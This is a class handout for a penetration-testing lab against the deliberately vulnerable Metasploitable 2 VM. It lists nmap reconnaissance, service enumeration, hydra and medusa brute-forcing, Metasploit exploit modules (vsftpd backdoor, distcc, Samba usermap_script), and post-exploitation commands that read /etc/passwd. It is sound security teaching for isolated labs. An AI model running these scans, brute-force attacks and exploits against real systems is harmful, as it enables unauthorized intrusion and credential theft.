# Class 26

## Introduction to Metasploitable 2

Metasploitable 2 is an intentionally vulnerable Ubuntu Linux VM built for practicing
penetration testing in a **legal, isolated lab environment**. Never run these
commands against systems you don't own or don't have written permission to test.

Setup assumption: Kali Linux (attacker) and Metasploitable2 (target) are both VMs
on the same **host-only / internal** virtual network, so they can't reach the
internet or your real LAN. Throughout, replace `192.168.0.199` with Metasploitable2's
IP (find it by logging into Metasploitable2 with `msfadmin`/`msfadmin` and running
`ifconfig`).

Default Metasploitable2 credentials: `msfadmin` / `msfadmin` (also `user`/`user`,
`service`/`service`, `root` has no password set by default on some images).

---

## 1. Discovery & Reconnaissance

These commands find and fingerprint the target before touching any service.

1. `ifconfig` (on Metasploitable2) — find the target's own IP address. -> done
2. `ping -c 4 192.168.0.199` — confirm the target is alive and reachable. -> done
3. `arp -a` — view the local ARP cache / discover hosts already talked to. -> done
4. `sudo netdiscover -r 192.168.0.0/24` — ARP-scan the subnet to find live hosts. -> done
5. `nmap -sn 192.168.0.0/24` — host-discovery-only scan (ping scan) of the subnet. -> done
6. `nmap -sS 192.168.0.199` — stealthy TCP SYN scan of the top 1000 ports. -> done
7. `nmap -p- 192.168.0.199` — scan **all** 65535 TCP ports.
8. `nmap -sU --top-ports 20 192.168.0.199` — scan common UDP ports. -> done
9. `nmap -sV 192.168.0.199` — service/version detection on open ports.
10. `nmap -O 192.168.0.199` — OS fingerprinting (needs sudo for raw sockets).
11. `nmap -A 192.168.0.199` — aggressive scan: OS detect + version detect + scripts + traceroute.
12. `nmap -sC -sV -p- 192.168.0.199 -oN nmap_full.txt` — full script+version scan saved to a file (what most real engagements start with).
13. `nmap --script vuln 192.168.0.199` — run nmap's vulnerability-detection script category.

---

## 2. Enumerating Specific Services

Metasploitable2 deliberately runs old, misconfigured daemons. Go port by port.

### FTP (port 21 — vsftpd 2.3.4, has a backdoor)
14. `nmap -p21 -sV --script ftp-anon 192.168.0.199` — check for anonymous FTP login.
15. `ftp 192.168.0.199` then login as `anonymous`/blank — confirm anonymous access.

### SSH (port 22)
16. `nmap -p22 -sV --script ssh2-enum-algos 192.168.0.199` — enumerate supported SSH algorithms.
17. `ssh msfadmin@192.168.0.199` — log in with default creds to confirm weak credentials.

### Telnet (port 23)
18. `nmap -p23 -sV 192.168.0.199` — confirm telnet banner (cleartext protocol — a teaching point about sniffing).
19. `telnet 192.168.0.199 23` — attempt a login to show credentials travel in plaintext.

### SMTP (port 25)
20. `nmap -p25 -sV --script smtp-commands 192.168.0.199` — list supported SMTP commands.
21. `nc -nv 192.168.0.199 25` then type `VRFY root` — user enumeration via VRFY.

### DNS (port 53)
22. `nmap -p53 -sV 192.168.0.199` — check if a DNS/bind service is exposed.
23. `dig @192.168.0.199 version.bind chaos txt` — attempt to leak BIND version info.

### HTTP (port 80) & misc web apps (DVWA, Mutillidae, TWiki, phpMyAdmin)
24. `nmap -p80 -sV --script http-enum 192.168.0.199` — discover common web directories/apps.
25. `curl -I http://192.168.0.199/` — grab HTTP headers/server banner.
26. `curl http://192.168.0.199/phpinfo.php` — pull PHP configuration disclosure page.
27. `whatweb http://192.168.0.199` — fingerprint the web technology stack.
28. `nikto -h http://192.168.0.199` — automated web vulnerability scan.
29. `dirb http://192.168.0.199/ /usr/share/wordlists/dirb/common.txt` — brute-force hidden directories.
30. `gobuster dir -u http://192.168.0.199 -w /usr/share/wordlists/dirb/common.txt` — faster alternative directory brute-forcer.

### RPC / NFS / Samba (ports 111, 139, 445, 2049)
31. `rpcinfo -p 192.168.0.199` — list registered RPC services (NFS, mountd, etc.).
32. `showmount -e 192.168.0.199` — list NFS exports (often world-writable `/`!).
33. `nmap -p139,445 -sV --script smb-os-discovery 192.168.0.199` — fingerprint Samba/OS over SMB.
34. `enum4linux -a 192.168.0.199` — full SMB enumeration: users, shares, policies.
35. `smbclient -L //192.168.0.199/ -N` — list SMB shares with a null session.

### MySQL (port 3306) & PostgreSQL (port 5432)
36. `nmap -p3306 -sV --script mysql-info 192.168.0.199` — fingerprint MySQL version/config.
37. `mysql -h 192.168.0.199 -u root` — attempt root login with no password (common on Metasploitable2).
38. `nmap -p5432 -sV --script pgsql-brute 192.168.0.199` — brute-force PostgreSQL credentials via script.

### VNC / X11 (ports 5900, 6000)
39. `nmap -p5900 -sV --script vnc-info 192.168.0.199` — check VNC authentication type (often "none").

### Java RMI / distccd / Ingreslock (ports 1099, 3632, 1524)
40. `nmap -p1099,3632,1524 -sV 192.168.0.199` — these three ports map directly to well-known Metasploit exploits (Java RMI registry, distcc, ingreslock backdoor shell).

### IRC backdoor (UnrealIRCd, port 6667)
41. `nmap -p6667 -sV --script irc-botnet-channels 192.168.0.199` — detect the backdoored UnrealIRCd service.

---

## 3. Credential Attacks

42. `hydra -l msfadmin -P /usr/share/wordlists/rockyou.txt ssh://192.168.0.199` — brute-force SSH login.
43. `hydra -L userlist.txt -P passlist.txt ftp://192.168.0.199` — brute-force FTP login with user+pass lists.
44. `medusa -h 192.168.0.199 -u root -P /usr/share/wordlists/rockyou.txt -M mysql` — alternative brute-forcer, here against MySQL.

---

## 4. Exploitation with Metasploit Framework

45. `msfconsole` — launch the Metasploit console.
46. `search vsftpd` — find the vsftpd 2.3.4 backdoor module.
    ```
    use exploit/unix/ftp/vsftpd_234_backdoor
    set RHOSTS 192.168.0.199
    run
    ```
47. `search distcc` — find and run the distccd remote code execution exploit.
    ```
    use exploit/unix/misc/distcc_exec
    set RHOSTS 192.168.0.199
    run
    ```
48. UnrealIRCd backdoor exploit:
    ```
    use exploit/unix/irc/unreal_ircd_3281_backdoor
    set RHOSTS 192.168.0.199
    run
    ```
49. Java RMI server exploit:
    ```
    use exploit/multi/misc/java_rmi_server
    set RHOSTS 192.168.0.199
    run
    ```
50. Samba "username map script" command injection (CVE-2007-2447):
    ```
    use exploit/multi/samba/usermap_script
    set RHOSTS 192.168.0.199
    run
    ```
51. Once you have a session: `sessions -l` then `sessions -i <id>` to interact with it.
52. Inside a Meterpreter/shell session: `sysinfo`, `getuid`, `whoami`, `cat /etc/passwd` — basic post-exploitation checks.

---

## 5. Suggested Teaching Flow (demo order)

1. Scan (nmap) → show open ports.
2. Enumerate each interesting port (FTP, SMB, HTTP, MySQL) → show what's leaking.
3. Pick the easiest win first: **vsftpd 2.3.4 backdoor** (command #46) — instant root shell, great "wow" moment.
4. Show **Samba usermap_script** (command #50) and **distcc** (#47) as second examples.
5. Wrap up with post-exploitation basics (#51–52) and a discussion of why each
   vulnerability exists (old software, default creds, misconfig) and how it's
   fixed in real environments (patching, disabling anonymous access, strong
   passwords, network segmentation).

## Notes on tooling
Most of these tools (`nmap`, `enum4linux`, `nikto`, `dirb`/`gobuster`, `hydra`,
`medusa`, `whatweb`, `msfconsole`) come preinstalled on Kali Linux / Parrot OS.
If teaching from a plain Ubuntu attacker box, install with:
```
sudo apt update && sudo apt install -y nmap enum4linux nikto dirb gobuster hydra medusa whatweb metasploit-framework smbclient
```
